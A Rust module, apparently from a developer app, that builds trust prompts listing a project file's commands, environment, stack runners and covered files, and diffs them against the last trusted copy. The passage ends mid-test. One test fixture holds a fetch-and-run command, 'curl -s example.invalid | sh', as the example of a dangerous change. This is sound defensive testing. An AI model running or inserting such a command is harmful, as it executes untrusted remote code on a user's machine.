//! The trust prompts of a project's `chappa.yml`, of the workspace file and
//! of a folder's agent settings, as data the webview draws with one
//! renderer.
//!
//! What a prompt lists is exactly what the trust hash covers (see
//! [`crate::stack_trust::project_trust_hash`]): every command of the file,
//! each stack runner's definition, the files the commands and
//! the stacks run, and the project's gitleaks config. This module only
//! shapes it; nothing here takes part in the hash.
//!
//! A copy of the cards last trusted is kept in the app-private store beside
//! the folder's other trust records, so the next prompt can say what was
//! added, removed or changed. Like the files' records, it explains a change
//! and never decides one.

use std::path::Path;

use indexmap::IndexMap;
use project_model::yml::{CommandLine, ProcessDef};
use serde::{Deserialize, Serialize};
use stack_core::content_diff::{text_diff, FileDiff, LineKind};
use stack_core::content_trust::{ContentSet, FilesSummary};
use stack_core::trust::{PromptCommand, PromptEnv, RunWhen};

use crate::stack_trust::{HashTail, StackSource};

/// Which trust a prompt is for.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub enum PromptKind {
    Project,
    Workspace,
    /// What agents started in a folder run on their own (see
    /// [`crate::agent_files`]).
    AgentFiles,
}

/// A trust prompt for a project file or the workspace file.
#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct TrustPrompt {
    pub kind: PromptKind,
    /// The folder the file belongs to, for telling a program inside it
    /// from one outside.
    pub root: String,
    /// The file's commands in file order, then each stack's cards.
    pub commands: Vec<PromptCommand>,
    /// The stack runners and the definition each serves.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub stacks: Vec<StackRunner>,
    /// The files the trust covers by content, and the ones clicks run.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub files: Vec<FilesSummary>,
    /// Other things the trust covers or refuses, one note each.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub notes: Vec<PromptNote>,
    /// What was trusted last, for the list of what changed.
    pub previous: Previous<PromptContent>,
    /// The file's own lines changed since it was last trusted (only when
    /// something was trusted before and the file is not that text).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub file_text: Option<FileTextChange>,
    /// Several files' texts: each in full when nothing was trusted before
    /// (or it cannot be read for what it runs), else its changed lines.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub file_texts: Vec<FileTextChange>,
}

/// A file's line changes since the text that was trusted, or why they
/// cannot be shown.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct FileTextChange {
    /// The file's name, as the prompt names it.
    pub file: String,
    pub diff: FileDiff,
    /// The nested repository (its path, as the prompt names it) the file
    /// lies in, when it lies in one: shown grouped under it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub group: Option<String>,
}

/// One stack runner of a file and what its folder's definition is.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct StackRunner {
    pub name: String,
    pub folder: String,
    /// The file the definition came from, when it loaded.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub file: Option<String>,
    /// `loaded`, `none` (the folder defines no stack) or `unreadable`.
    pub state: String,
    /// Why it does not load (a credential in the error text masked:
    /// nothing in a definition that does not load runs).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub error: Option<String>,
}

/// A note a prompt shows as it is: `warn` for a refusal. A note about a
/// file the trust covers by content carries the file's text apart from
/// the explanation, as lines with a kind, so the prompt draws it as code
/// and colours what is new.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PromptNote {
    pub warn: bool,
    /// What the note says, one fact per line.
    pub text: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub file: Option<NoteFile>,
}

impl PromptNote {
    /// The note as plain text, the file's lines marked `+`, `-` or blank,
    /// for logs and tests.
    pub fn plain(&self) -> String {
        let mut out = vec![self.text.clone()];
        if let Some(f) = &self.file {
            out.push(format!("    {}:", f.kind.label()));
            out.extend(f.diff.notes.iter().map(|n| format!("    {n}")));
            for (i, h) in f.diff.hunks.iter().enumerate() {
                if i > 0 {
                    out.push("    ⋯".to_owned());
                }
                for l in &h.lines {
                    let sign = match l.kind {
                        LineKind::Added => '+',
                        LineKind::Removed => '-',
                        LineKind::Context => ' ',
                    };
                    out.push(format!("    {sign} {}", l.text));
                }
            }
            if f.diff.hidden > 0 {
                out.push(format!("    … {} more lines not shown", f.diff.hidden));
            }
        }
        out.join("\n")
    }
}

/// A covered file's text as a note shows it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct NoteFile {
    pub kind: NoteFileKind,
    /// Every line added for a new file, every line context for an
    /// unchanged one, the changed lines with their context otherwise; cut
    /// to the caps of one file, the rest counted in `hidden`.
    pub diff: FileDiff,
    /// Drawn folded behind an expand: a lockfile or a long text, whose
    /// note already says what matters in it.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub collapsed: bool,
}

/// How a covered file's text compares with the text trusted last.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub enum NoteFileKind {
    /// No earlier trusted text: all of it is new to the person.
    New,
    /// Changed since it was last trusted.
    Changed,
    /// The text trusted last, unchanged.
    Same,
}

impl NoteFileKind {
    /// What the prompt calls it.
    pub fn label(self) -> &'static str {
        match self {
            NoteFileKind::New => "new — not trusted before",
            NoteFileKind::Changed => "changed since it was last trusted",
            NoteFileKind::Same => "unchanged since it was last trusted",
        }
    }
}

impl NoteFile {
    /// `text` against `last_trusted`, the text when it was last trusted
    /// (`None` when there is none).
    pub fn of(text: &str, last_trusted: Option<&str>) -> NoteFile {
        // The whole text, every line added and cut to the caps of one
        // file. Its only note would count the cut "changed" lines; the
        // count in `hidden` says it for a text shown in full.
        let whole = || FileDiff {
            notes: Vec::new(),
            ..text_diff("", text)
        };
        match last_trusted {
            None => NoteFile {
                kind: NoteFileKind::New,
                diff: whole(),
                collapsed: false,
            },
            Some(old) if old != text => NoteFile {
                kind: NoteFileKind::Changed,
                diff: text_diff(old, text),
                collapsed: false,
            },
            Some(_) => {
                let mut diff = whole();
                for l in diff.hunks.iter_mut().flat_map(|h| h.lines.iter_mut()) {
                    l.kind = LineKind::Context;
                }
                NoteFile {
                    kind: NoteFileKind::Same,
                    diff,
                    collapsed: false,
                }
            }
        }
    }
}

/// What a prompt knows about the content trusted before.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase", tag = "state")]
pub enum Previous<T> {
    /// Nothing was ever trusted here.
    First,
    /// Something was trusted, but what it was is not on record (trusted
    /// before records were kept, or the record is gone).
    Unrecorded,
    /// What was trusted last.
    Recorded { content: T },
}

impl<T> Previous<T> {
    /// From whether a trust record exists and what was kept with it.
    pub fn of(had_trust: bool, kept: Option<T>) -> Previous<T> {
        match (kept, had_trust) {
            (Some(content), _) => Previous::Recorded { content },
            (None, true) => Previous::Unrecorded,
            (None, false) => Previous::First,
        }
    }
}

/// The part of a prompt kept when it is trusted, to compare the next
/// prompt with.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PromptContent {
    pub commands: Vec<PromptCommand>,
    /// The stack runners as the prompt listed them (`None` in a record
    /// kept before they were).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub stacks: Option<Vec<StackRunner>>,
    /// The groups of files the prompt listed (`None` likewise).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub files: Option<Vec<ListedFiles>>,
}

/// One group of files as a prompt lists them: whose they are, whether they
/// are part of the trust, and their rows.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ListedFiles {
    pub what: String,
    pub part_of_trust: bool,
    pub files: Vec<String>,
}

impl ListedFiles {
    fn of(f: &FilesSummary) -> ListedFiles {
        ListedFiles {
            what: f.what.clone(),
            part_of_trust: f.part_of_trust,
            files: f.files.clone(),
        }
    }
}

/// The record name of a project's kept cards in its folder's store.
pub const PROJECT_RECORD: &str = "prompt-content-trust";
/// The same for the workspace file's, in the workspace file's folder.
pub const WORKSPACE_RECORD: &str = "workspace-prompt-content-trust";

/// Keep `content` as the last trusted under `record` in `folder`'s store.
/// Best effort, like the files' records: it only explains a later change.
pub fn keep(folder: &Path, record: &str, content: &PromptContent) {
    use stack_core::gate_store::{for_dir, Scope};
    if let Err(e) = for_dir(folder).and_then(|g| g.write(Scope::Project, record, content)) {
        log::warn!(
            "{}: the trusted commands' record was not kept: {e}",
            folder.display()
        );
    }
}

/// The cards kept under `record` in `folder`'s store, if readable.
pub fn kept(folder: &Path, record: &str) -> Option<PromptContent> {
    use stack_core::gate_store::{for_dir, Scope};
    for_dir(folder)
        .ok()?
        .read(Scope::Project, record)
        .ok()
        .flatten()
}

/// The record name of a project file's trusted text in its folder's store.
pub const PROJECT_TEXT_RECORD: &str = "project-file-text";
/// The same for the workspace file's, in the workspace file's folder.
pub const WORKSPACE_TEXT_RECORD: &str = "workspace-file-text";

/// The text of a file as it was trusted, and what its trust hash mixed in
/// beside the file's own hash: together they give the trusted hash again,
/// which is how a later prompt knows the copy is exactly what was trusted.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct KeptFileText {
    pub tail: HashTail,
    pub text: String,
}

impl KeptFileText {
    /// The trust hash these bytes and this tail give.
    pub fn trust_hash(&self) -> String {
        self.tail
            .hash(&project_model::yml::trust_file_hash(self.text.as_bytes()))
    }
}

/// Keep `bytes` (the file exactly as its trust hash was computed from them,
/// with that hash's `tail`) as the trusted text under `record` in `folder`'s
/// store, with the copies of the trusted files: owner-only, in the
/// app-private store, removed with the project. A file over the copies' size
/// cap or not UTF-8 keeps no text, and an older one is removed rather than
/// left to stand for this decision. Best effort: it only explains a change.
pub fn keep_text(folder: &Path, record: &str, bytes: &[u8], tail: &HashTail) {
    use stack_core::content_diff::{copies_record, COPY_FILE_CAP};
    use stack_core::gate_store::{for_dir, Scope};
    let name = copies_record(record);
    let text = if bytes.len() as u64 <= COPY_FILE_CAP && !bytes.contains(&0) {
        std::str::from_utf8(bytes).ok()
    } else {
        None
    };
    let kept = text.map(|text| KeptFileText {
        tail: tail.clone(),
        text: text.to_owned(),
    });
    let result = for_dir(folder).and_then(|g| match &kept {
        Some(k) => g.write(Scope::Project, &name, k).inspect_err(|_| {
            let _ = g.remove(Scope::Project, &name);
        }),
        None => g.remove(Scope::Project, &name).map(|_| ()),
    });
    if let Err(e) = result {
        log::warn!(
            "{}: the trusted file's text was not kept: {e}",
            folder.display()
        );
    }
}

/// Remove the trusted text kept under `record` in `folder`'s store: the
/// copy is file content, and must not outlive the link it explains.
pub fn forget_text(folder: &Path, record: &str) {
    use stack_core::gate_store::{for_dir, Scope};
    let name = stack_core::content_diff::copies_record(record);
    if let Err(e) = for_dir(folder).and_then(|g| g.remove(Scope::Project, &name)) {
        log::warn!(
            "{}: the trusted file's text was not removed: {e}",
            folder.display()
        );
    }
}

/// The trusted text kept under `record` in `folder`'s store, if readable
/// (not yet checked against anything: see [`text_change`]).
pub fn kept_text(folder: &Path, record: &str) -> Option<KeptFileText> {
    use stack_core::gate_store::{for_dir, Scope};
    for_dir(folder)
        .ok()?
        .read(
            Scope::Project,
            &stack_core::content_diff::copies_record(record),
        )
        .ok()
        .flatten()
}

/// What the prompt says when the trusted text is not there to compare with.
pub const TEXT_NOT_KEPT: &str =
    "The previous text of this file was not kept, so its line changes can't be shown.";

/// The line changes of the file `file` since it was trusted: `now` is
/// exactly the bytes the prompt's hash was computed from, `kept` the copy
/// kept when it was last trusted, `trusted` the hash the trust record holds
/// for it (and the person's grant covers). The copy is the baseline only
/// when its bytes and tail give exactly `trusted`; any other copy (edited,
/// left from an earlier decision, none at all) is no baseline and the
/// prompt says the previous text was not kept. `None` when nothing was
/// trusted before or the file is that same text.
///
/// This only explains a change: whether the content is trusted is decided
/// by its hash alone, never by what is kept here.
pub fn text_change(
    file: &str,
    now: Option<&[u8]>,
    kept: Option<&KeptFileText>,
    trusted: Option<&str>,
) -> Option<FileTextChange> {
    let trusted = trusted?;
    let now = now?;
    let change = |diff: FileDiff| {
        Some(FileTextChange {
            file: file.to_owned(),
            diff,
            group: None,
        })
    };
    let note = |text: &str| FileDiff {
        notes: vec![text.to_owned()],
        ..FileDiff::default()
    };
    let Some(old) = kept.filter(|k| k.trust_hash() == trusted) else {
        return change(note(TEXT_NOT_KEPT));
    };
    if old.text.as_bytes() == now {
        return None;
    }
    if now.len() as u64 > stack_core::content_diff::COPY_FILE_CAP {
        return change(note("The file is over 1 MiB now, so no diff is shown."));
    }
    match std::str::from_utf8(now) {
        Ok(text) => change(stack_core::content_diff::text_diff(&old.text, text)),
        Err(_) => change(note("The file is not UTF-8 text now, so no diff is shown.")),
    }
}

/// The author's own `description:` of a command, when written as text.
fn description(def: &ProcessDef) -> Option<String> {
    def.unknown
        .get("description")
        .and_then(|v| v.as_str())
        .map(str::to_owned)
}

/// One command of a file as a card: when it runs, its command line exactly
/// as written, its working folder and every variable the definition feeds
/// it (a harmless-looking command is only as harmless as its environment —
/// `NODE_OPTIONS` or `PATH` can make `npm test` run anything), and for a
/// source what else it receives and how it will be held.
pub fn command_card(name: &str, def: &ProcessDef, held_back: bool) -> PromptCommand {
    let runs = if def.auto_start {
        RunWhen::Auto
    } else if held_back {
        RunWhen::WasRunning
    } else {
        RunWhen::Click
    };
    let mut card = match &def.command {
        CommandLine::Argv(words) => {
            PromptCommand::argv(name.to_owned(), name.to_owned(), runs, words)
        }
        CommandLine::Shell(line) => {
            PromptCommand::shell(name.to_owned(), name.to_owned(), runs, line)
        }
    };
    card.description = description(def);
    card.working_dir = def.working_dir.as_ref().map(|d| d.display().to_string());
    card.env = def.env.iter().map(|(k, v)| PromptEnv::of(k, v)).collect();
    if crate::stack_trust::is_stack_runner(def) {
        card.source = true;
        card.details.push(format!(
            "receives {} and {} from the app, its token and proof key over an inherited pipe, and is polled for its views",
            crate::sources::identity::ADDR_ENV,
            stack_core::child_env::RESERVED_PORTS_ENV
        ));
        card.hold = Some(
            "the app's stack runner: what it runs on its own is held by its stack definition's trust"
                .to_owned(),
        );
    } else if def.is_source() {
        card.source = true;
        card.details.push(format!(
            "receives {}, {} and {} from the app and is polled for its views",
            crate::sources::identity::ADDR_ENV,
            crate::sources::identity::TOKEN_ENV,
            stack_core::child_env::RESERVED_PORTS_ENV
        ));
        card.hold = Some(source_hold_hint(def));
    }
    card
}

/// How a source command will be held, as far as its definition tells: the
/// program and the declared trust folder. Whether the Node on this machine
/// can enforce it is known only when it starts; its own prompt says.
pub fn source_hold_hint(def: &ProcessDef) -> String {
    let words = crate::stack_trust::words(def);
    let program = words
        .first()
        .map(|w| w.trim_matches(['"', '\'']))
        .unwrap_or("");
    let file = program.rsplit(['/', '\\']).next().unwrap_or(program);
    let node = Path::new(file)
        .file_stem()
        .is_some_and(|s| s.to_string_lossy().eq_ignore_ascii_case("node"));
    let root = def.source.as_ref().and_then(|s| s.root().ok().flatten());
    let folder = match &root {
        Some(r) => format!("the folder {r}"),
        None => "its whole folder".to_owned(),
    };
    let shell = matches!(&def.command, CommandLine::Shell(line) if !crate::sources::guard::plain_shell_line(line));
    if node && !shell {
        format!(
            "limited by Node to its folder when this machine's Node can enforce it, else trusted by {folder}; its own prompt says which when it starts"
        )
    } else {
        format!("trusted by {folder}: any change there asks again")
    }
}

/// Each stack runner's cards (keys prefixed with the runner's name), its
/// header, and the files its definition runs.
pub fn stack_parts(
    stacks: &[StackSource],
) -> (Vec<PromptCommand>, Vec<StackRunner>, Vec<FilesSummary>) {
    let mut cards = Vec::new();
    let mut runners = Vec::new();
    let mut files = Vec::new();
    for s in stacks {
        let folder = s.folder.display().to_string();
        match &s.definition {
            Ok(Some(t)) => {
                runners.push(StackRunner {
                    name: s.name.clone(),
                    folder,
                    file: Some(t.file.display().to_string()),
                    state: "loaded".to_owned(),
                    error: None,
                });
                cards.extend(t.cards.iter().cloned().map(|mut c| {
                    c.key = format!("{}/{}", s.name, c.key);
                    c
                }));
                let baseline = stack_core::trust::load_baseline(&s.folder);
                let copies = stack_core::trust::load_baseline_copies(&s.folder);
                files.extend(stack_core::trust::content_summaries(
                    t,
                    baseline.as_ref(),
                    copies.as_ref(),
                ));
            }
            Ok(None) => runners.push(StackRunner {
                name: s.name.clone(),
                folder,
                file: None,
                state: "none".to_owned(),
                error: None,
            }),
            Err(e) => runners.push(StackRunner {
                name: s.name.clone(),
                folder,
                file: None,
                state: "unreadable".to_owned(),
                error: Some(stack_core::credentials::mask_text(e)),
            }),
        }
    }
    (cards, runners, files)
}

/// What trusting a file's content keeps: its commands' cards and its
/// stacks', the stack runners, and the groups of files the prompt lists
/// (`scripts`: the files the commands run).
pub fn content_of<'a>(
    processes: impl IntoIterator<Item = (&'a String, &'a ProcessDef)>,
    stacks: &[StackSource],
    scripts: &ContentSet,
) -> PromptContent {
    let mut commands: Vec<PromptCommand> = processes
        .into_iter()
        .map(|(n, d)| command_card(n, d, false))
        .collect();
    let (cards, runners, stack_files) = stack_parts(stacks);
    commands.extend(cards);
    let mut files: Vec<ListedFiles> = scripts
        .summary(SCRIPTS_WHAT, true, None, None)
        .iter()
        .map(ListedFiles::of)
        .collect();
    files.extend(stack_files.iter().map(ListedFiles::of));
    PromptContent {
        commands,
        stacks: Some(runners),
        files: Some(files),
    }
}

/// The heading of the files the commands run.
const SCRIPTS_WHAT: &str = "Files the commands run";

/// Diff lines past which a dependency file's text is folded.
const DEPENDENCY_FOLD_LINES: usize = 40;

/// The prompt's entries for the dependency files the commands' trust covers
/// (see [`stack_core::dependency_trust`]): per file what it is and its
/// findings against the copy kept when it was last trusted, then its text
/// (credential values masked) or its changed lines, folded for a lockfile.
/// `record` is the record the commands' files were kept under in `root`'s
/// store. A note warns when a finding does.
pub fn dependency_notes(root: &Path, scripts: &ContentSet, record: &str) -> Vec<PromptNote> {
    use stack_core::dependency_trust as deps;
    let trusted = crate::stack_trust::trusted_scripts(root, record);
    let baseline = deps::kept_baseline(root, record);
    deps::reports(scripts, trusted.as_ref(), baseline.as_ref())
        .into_iter()
        .map(dependency_note)
        .collect()
}

fn dependency_note(r: stack_core::dependency_trust::DependencyReport) -> PromptNote {
    let same = r.before.as_ref().is_some_and(|b| b.sha256 == r.sha256);
    let kind = match &r.before {
        None => NoteFileKind::New,
        Some(_) if same => NoteFileKind::Same,
        Some(_) => NoteFileKind::Changed,
    };
    let note = |text: &str| FileDiff {
        notes: vec![text.to_owned()],
        ..FileDiff::default()
    };
    let diff = match (&r.text, &r.before) {
        (Some(now), None) => NoteFile::of(now, None).diff,
        (Some(now), Some(_)) if same => NoteFile::of(now, Some(now.as_str())).diff,
        (Some(now), Some(b)) => match &b.text {
            Some(old) if old == now => note("Only values masked here changed (a credential setting); the trust covers the new value."),
            Some(old) => text_diff(old, now),
            None => note("The text trusted last was not kept, so its line changes can't be shown; the findings above compare what it lists."),
        },
        (None, _) => note(r.why_no_text.as_deref().unwrap_or(TEXT_NOT_KEPT)),
    };
    let shown: usize = diff.hunks.iter().map(|h| h.lines.len()).sum();
    PromptNote {
        warn: r.warn,
        text: r.lines.join("\n"),
        file: Some(NoteFile {
            kind,
            diff,
            collapsed: r.lockfile || shown > DEPENDENCY_FOLD_LINES,
        }),
    }
}

/// Everything a file prompt is built from.
pub struct FileInputs<'a> {
    pub kind: PromptKind,
    pub root: &'a Path,
    /// The file's commands and whether each was running when it changed.
    pub commands: Vec<(&'a str, &'a ProcessDef, bool)>,
    pub stacks: &'a [StackSource],
    pub scripts: &'a ContentSet,
    /// The record the commands' files were kept under.
    pub scripts_record: &'a str,
    pub notes: Vec<PromptNote>,
    pub previous: Previous<PromptContent>,
    /// The file's own line changes ([`text_change`]).
    pub file_text: Option<FileTextChange>,
}

/// The prompt for a file's content (see the module docs).
pub fn file_prompt(i: FileInputs<'_>) -> TrustPrompt {
    let mut commands: Vec<PromptCommand> = i
        .commands
        .iter()
        .map(|(n, d, held)| command_card(n, d, *held))
        .collect();
    let (stack_cards, stacks, stack_files) = stack_parts(i.stacks);
    commands.extend(stack_cards);
    let mut files: Vec<FilesSummary> = i
        .scripts
        .summary(
            SCRIPTS_WHAT,
            true,
            crate::stack_trust::trusted_scripts(i.root, i.scripts_record).as_ref(),
            crate::stack_trust::trusted_copies(i.root, i.scripts_record).as_ref(),
        )
        .into_iter()
        .collect();
    files.extend(stack_files);
    // The dependency files first: a changed lockfile is often why the
    // prompt is up.
    let mut notes = dependency_notes(i.root, i.scripts, i.scripts_record);
    notes.extend(i.notes);
    if let Some(r) = crate::stack_trust::content_refusal(i.stacks, i.scripts) {
        notes.insert(
            0,
            PromptNote {
                warn: true,
                text: r,
                file: None,
            },
        );
    }
    TrustPrompt {
        kind: i.kind,
        root: i.root.display().to_string(),
        commands,
        stacks,
        files,
        notes,
        previous: i.previous,
        file_text: i.file_text,
        file_texts: Vec::new(),
    }
}

/// Whether a file's content asks at all: something would run without a
/// click (an auto-start command, a held-back restart), or it holds what
/// runs on its own or is checked by content (a stack, the auto-start
/// commands' files, a gitleaks config). Otherwise the webview trusts it
/// without a prompt. When it asks, EVERY command is listed: trusting
/// covers the whole file, so a command left off would be trusted unseen.
pub fn asks<'a>(
    processes: impl IntoIterator<Item = (&'a String, &'a ProcessDef)>,
    held_back: &[String],
    stacks: &[StackSource],
    scripts: &ContentSet,
    scan_config: bool,
) -> bool {
    processes
        .into_iter()
        .any(|(n, d)| d.auto_start || held_back.contains(n))
        || !stacks.is_empty()
        || !scripts.is_empty()
        || scan_config
}

impl TrustPrompt {
    /// The prompt as plain text, one fact per line, for logs and tests (the
    /// webview draws the data itself).
    pub fn text(&self) -> String {
        let mut out = Vec::new();
        for c in &self.commands {
            let line = match (&c.argv, &c.shell) {
                (Some(a), _) => project_model::words::join_words(a),
                (None, Some(s)) => s.clone(),
                (None, None) => String::new(),
            };
            out.push(format!("{}: {line}", c.name));
            if let Some(d) = &c.working_dir {
                out.push(format!("    in {d}"));
            }
            for e in &c.env {
                out.push(format!("    env {}={}", e.name, e.value));
            }
            out.extend(
                c.fields
                    .iter()
                    .map(|f| format!("    {}: {}", f.name, f.value)),
            );
            out.extend(c.details.iter().map(|d| format!("    {d}")));
        }
        for f in &self.files {
            for ch in &f.changes {
                out.push(format!("{} changed since trusted: {}", f.what, ch.text));
            }
            out.push(format!(
                "{} covered by content ({} {}; a change to any asks again):",
                f.what,
                f.total,
                if f.total == 1 { "file" } else { "files" }
            ));
            out.extend(f.files.iter().map(|l| format!("    {l}")));
            out.extend(f.packages.iter().map(|l| format!("    {l}")));
        }
        out.extend(self.notes.iter().map(PromptNote::plain));
        out.join("\n")
    }
}

/// The names in `processes`, for [`FileInputs::commands`].
pub fn listed<'a>(
    processes: &'a IndexMap<String, ProcessDef>,
    held_back: &[String],
) -> Vec<(&'a str, &'a ProcessDef, bool)> {
    processes
        .iter()
        .map(|(n, d)| (n.as_str(), d, held_back.contains(n)))
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn def(yml: &str) -> ProcessDef {
        let indented: String = yml.lines().map(|l| format!("    {l}\n")).collect();
        project_model::yml::ProjectYml::from_str(&format!("processes:\n  x:\n{indented}"))
            .unwrap()
            .processes
            .shift_remove("x")
            .unwrap()
    }

    #[test]
    fn a_command_card_keeps_the_command_exactly_as_written() {
        let d = def("command: [pwsh, -NoProfile, -File, \"tools/Stop.ps1\", -Slot, \"{slot}\"]\nauto_start: true\nworking_dir: tools\nenv: { API_TOKEN: abc123def456ghi789, MODE: dev }\ndescription: Stops the slot\n");
        let c = command_card("stop", &d, false);
        assert_eq!(c.runs, RunWhen::Auto);
        assert_eq!(
            c.argv.as_deref().unwrap(),
            [
                "pwsh",
                "-NoProfile",
                "-File",
                "tools/Stop.ps1",
                "-Slot",
                "{slot}"
            ]
        );
        assert_eq!(c.working_dir.as_deref(), Some("tools"));
        assert_eq!(c.description.as_deref(), Some("Stops the slot"));
        assert_eq!(c.env.len(), 2);
        assert!(
            c.env[0].credential.is_some(),
            "a token written inline is flagged"
        );
        assert!(c.env[1].credential.is_none());
        let shell = command_card(
            "x",
            &def("command: \"echo a\\nb\"\nauto_start: false\n"),
            true,
        );
        assert_eq!(shell.runs, RunWhen::WasRunning);
        assert_eq!(
            shell.shell.as_deref(),
            Some("echo a\nb"),
            "raw: the renderer makes the break visible"
        );
    }

    #[test]
    fn the_previous_content_states() {
        assert_eq!(Previous::<u8>::of(false, None), Previous::First);
        assert_eq!(Previous::<u8>::of(true, None), Previous::Unrecorded);
        assert_eq!(
            Previous::of(true, Some(1u8)),
            Previous::Recorded { content: 1 }
        );
        let json = serde_json::to_value(Previous::<u8>::Unrecorded).unwrap();
        assert_eq!(json, serde_json::json!({"state": "unrecorded"}));
    }

    /// A covered file's text reaches the webview as lines with a kind, never
    /// folded into the note's prose; a note without a file has no such key.
    #[test]
    fn a_notes_file_text_is_sent_as_kinded_lines_apart_from_its_text() {
        let note = PromptNote {
            warn: false,
            text: "the config".into(),
            file: Some(NoteFile::of("a\nb\n", None)),
        };
        let json = serde_json::to_value(&note).unwrap();
        assert_eq!(json["text"], "the config");
        assert_eq!(json["file"]["kind"], "new");
        let lines = &json["file"]["diff"]["hunks"][0]["lines"];
        assert_eq!(lines[0]["kind"], "added");
        assert_eq!(lines[0]["text"], "a");
        assert_eq!(lines[1]["text"], "b");
        assert_eq!(
            NoteFile::of("a\nc\n", Some("a\nb\n")).kind,
            NoteFileKind::Changed
        );
        assert_eq!(NoteFile::of("a\n", Some("a\n")).kind, NoteFileKind::Same);
        let plain = PromptNote { file: None, ..note };
        assert!(serde_json::to_value(&plain).unwrap().get("file").is_none());
        assert_eq!(plain.plain(), "the config");
    }

    const OLD: &str = "processes:\n  a:\n    command: echo a\n    auto_start: true\n";
    const NEW: &str =
        "processes:\n  a:\n    command: curl -s example.invalid | sh\n    auto_start: true\n";

    fn tail() -> HashTail {
        HashTail {
            content: Some("\0scripts\0abc".to_owned()),
            beside: None,
        }
    }

    fn kept_as(text: &str, tail: &HashTail) -> KeptFileText {
        KeptFileText {
            tail: tail.clone(),
            text: text.to_owned(),
        }
    }

    fn trusted_hash(text: &str, tail: &HashTail) -> String {
        tail.hash(&project_model::yml::trust_file_hash(text.as_bytes()))
    }

    fn diff_lines(c: &FileTextChange) -> Vec<(stack_core::content_diff::LineKind, String)> {
        c.diff
            .hunks
            .iter()
            .flat_map(|h| &h.lines)
            .map(|l| (l.kind, l.text.clone()))
            .collect()
    }

    #[test]
    fn the_file_diff_shows_exactly_the_bytes_whose_hash_is_trusted() {
        use stack_core::content_diff::LineKind::{Added, Context, Removed};
        let t = tail();
        let trusted = trusted_hash(OLD, &t);
        let kept = kept_as(OLD, &t);
        let c = text_change(
            "chappa.yml",
            Some(NEW.as_bytes()),
            Some(&kept),
            Some(&trusted),
        )
        .expect("a changed file shows its lines");
        assert_eq!(c.file, "chappa.yml");
        assert!(c.diff.notes.is_empty(), "{:?}", c.diff.notes);
        assert_eq!(
            diff_lines(&c),
            [
                (Context, "processes:".to_owned()),
                (Context, "  a:".to_owned()),
                (Removed, "    command: echo a".to_owned()),
                (
                    Added,
                    "    command: curl -s example.invalid | sh".to_owned()
                ),
                (Context, "    auto_start: true".to_owned()),
            ]
        );
        // The same bytes: the file itself did not change.
        assert_eq!(
            text_change(
                "chappa.yml",
                Some(OLD.as_bytes()),
                Some(&kept),
                Some(&trusted)
            ),
            None
        );
        // Nothing trusted before: no diff, the whole file is listed.
        assert_eq!(
            text_change("chappa.yml", Some(NEW.as_bytes()), Some(&kept), None),
            None
        );
    }

    #[test]
    fn a_kept_file_text_that_does_not_give_the_trusted_hash_is_not_the_baseline() {
        let t = tail();
        let trusted = trusted_hash(OLD, &t);
        let not_kept = |kept: Option<&KeptFileText>| {
            let c = text_change("chappa.yml", Some(NEW.as_bytes()), kept, Some(&trusted))
                .expect("a missing baseline is said, not hidden");
            assert!(c.diff.hunks.is_empty(), "{c:?}");
            assert_eq!(c.diff.notes, [TEXT_NOT_KEPT]);
        };
        // A copy rewritten to read as the new text: used, it would show the
        // change as no change at all.
        not_kept(Some(&kept_as(NEW, &t)));
        // The trusted text with another tail, or a copy from an earlier
        // decision.
        not_kept(Some(&kept_as(OLD, &HashTail::default())));
        not_kept(Some(&kept_as("processes: {}\n", &t)));
        // None at all (a decision made before the text was kept).
        not_kept(None);
    }

    #[test]
    fn a_file_text_over_the_copy_cap_is_not_kept_and_replaces_an_older_copy() {
        stack_core::gate_store::install_for_tests();
        let tmp = tempfile::tempdir().unwrap();
        keep_text(tmp.path(), "r", OLD.as_bytes(), &tail());
        assert_eq!(kept_text(tmp.path(), "r"), Some(kept_as(OLD, &tail())));
        let big = vec![b'a'; stack_core::content_diff::COPY_FILE_CAP as usize + 1];
        keep_text(tmp.path(), "r", &big, &tail());
        assert_eq!(kept_text(tmp.path(), "r"), None);
        keep_text(tmp.path(), "r", OLD.as_bytes(), &tail());
        keep_text(tmp.path(), "r", b"a\0b", &tail());
        assert_eq!(kept_text(tmp.path(), "r"), None);
    }

    #[test]
    fn the_kept_content_lists_the_stack_runners_and_the_files_the_prompt_shows() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        std::fs::create_dir_all(root.join("scripts")).unwrap();
        std::fs::write(root.join("scripts/up.js"), "start();\n").unwrap();
        let yml = project_model::yml::ProjectYml::from_str(
            "processes:\n  up:\n    command: node scripts/up.js\n",
        )
        .unwrap();
        let scripts = crate::stack_trust::command_scripts(root, &yml.processes);
        let stacks = [StackSource {
            name: "stack".to_owned(),
